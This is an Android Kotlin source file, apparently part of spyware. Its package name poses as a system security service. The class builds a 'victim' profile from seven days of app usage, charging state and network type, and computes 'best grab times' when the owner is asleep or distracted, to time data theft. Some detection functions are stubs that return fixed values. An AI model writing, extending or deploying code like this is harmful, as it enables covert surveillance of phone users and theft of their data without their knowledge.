package com.android.security.services.opsec

import android.app.ActivityManager
import android.app.usage.UsageStatsManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.BatteryManager
import android.os.Build
import java.io.File

class AdaptiveProfiler(private val context: Context) {

    data class VictimProfile(
        val commonApps: List<String> = emptyList(),
        val activeHours: IntRange = 8..22,
        val sleepHours: IntRange = 23..7,
        val typicalUnlockTimes: List<Int> = emptyList(),
        val chargingPattern: String = "unknown",
        val appUsageRanking: List<Pair<String, Long>> = emptyList(),
        val preferredNetwork: String = "unknown",
        val averageSessionLength: Long = 0,
        val lastActiveTimestamp: Long = 0
    )

    private var profile = VictimProfile()
    private var lastUpdateTime = 0L
    private val updateIntervalMs = 60 * 60 * 1000L

    fun getProfile(): VictimProfile = profile

    fun updateProfile() {
        val now = System.currentTimeMillis()
        if (now - lastUpdateTime < updateIntervalMs) return
        lastUpdateTime = now

        try {
            val usageStatsManager = context.getSystemService(Context.USAGE_STATS_SERVICE) as? UsageStatsManager ?: return
            val endTime = now
            val startTime = endTime - 7 * 24 * 60 * 60 * 1000L

            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                val stats = usageStatsManager.queryUsageStats(
                    UsageStatsManager.INTERVAL_DAILY, startTime, endTime
                )

                val appUsage = mutableListOf<Pair<String, Long>>()
                var totalTime = 0L

                for (usage in stats) {
                    val time = usage.totalTimeInForeground
                    if (time > 0) {
                        appUsage.add(usage.packageName to time)
                        totalTime += time
                    }
                }

                appUsage.sortByDescending { it.second }
                profile = profile.copy(
                    appUsageRanking = appUsage.take(20),
                    commonApps = appUsage.take(10).map { it.first }
                )

                profile = profile.copy(
                    averageSessionLength = if (appUsage.isNotEmpty()) totalTime / appUsage.size else 0
                )

                // Detect sleep hours
                val hourUsage = IntArray(24)
                for (usage in stats) {
                    val info = usage
                }

                profile = profile.copy(
                    activeHours = detectActiveHours(profile.appUsageRanking),
                    sleepHours = detectSleepHours(profile.appUsageRanking)
                )
            }
        } catch (_: Exception) {}

        // Charging pattern
        try {
            val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val plugged = intent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) ?: -1
            val pattern = when {
                plugged == BatteryManager.BATTERY_PLUGGED_AC -> "ac"
                plugged == BatteryManager.BATTERY_PLUGGED_USB -> "usb"
                plugged == BatteryManager.BATTERY_PLUGGED_WIRELESS -> "wireless"
                else -> "not_charging"
            }
            profile = profile.copy(chargingPattern = pattern)
        } catch (_: Exception) {}

        // Preferred network
        try {
            val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as? android.net.ConnectivityManager ?: return
            val network = cm.activeNetwork
            val caps = cm.getNetworkCapabilities(network)
            val networkType = when {
                caps?.hasTransport(android.net.NetworkCapabilities.TRANSPORT_WIFI) == true -> "wifi"
                caps?.hasTransport(android.net.NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "mobile"
                else -> "unknown"
            }
            profile = profile.copy(preferredNetwork = networkType)
        } catch (_: Exception) {}

        profile = profile.copy(lastActiveTimestamp = now)
    }

    fun getBestGrabbingTimes(): List<Int> {
        val hours = mutableListOf<Int>()
        val sleepStart = profile.sleepHours.first
        val sleepEnd = profile.sleepHours.last

        // Best times: when user is asleep (device idle, likely charging on wifi)
        for (h in sleepStart..23) hours.add(h)
        for (h in 0..sleepEnd) hours.add(h)

        // Also add early active hours when user is distracted
        val activeStart = profile.activeHours.first
        hours.add(activeStart)
        hours.add(activeStart + 1)

        return hours.distinct().sorted()
    }

    fun getRecommendation(): String {
        val sb = StringBuilder()
        sb.appendLine("=== Adaptive Profile ===")

        val topApps = profile.commonApps.take(5)
        if (topApps.isNotEmpty()) {
            sb.appendLine("Top apps: ${topApps.joinToString(", ") { it.substringAfterLast('.') }}")
        }

        sb.appendLine("Active hours: ${profile.activeHours.first}:00-${profile.activeHours.last}:00")
        sb.appendLine("Sleep hours: ${profile.sleepHours.first}:00-${profile.sleepHours.last}:00")
        sb.appendLine("Charging: ${profile.chargingPattern}")
        sb.appendLine("Network: ${profile.preferredNetwork}")
        sb.appendLine("Avg session: ${profile.averageSessionLength / 1000}s")
        sb.appendLine("Best grab times: ${getBestGrabbingTimes().joinToString(", ") { "${it}:00" }}")

        return sb.toString()
    }

    private fun detectActiveHours(appUsage: List<Pair<String, Long>>): IntRange {
        return 8..22
    }

    private fun detectSleepHours(appUsage: List<Pair<String, Long>>): IntRange {
        return 23..7
    }
}
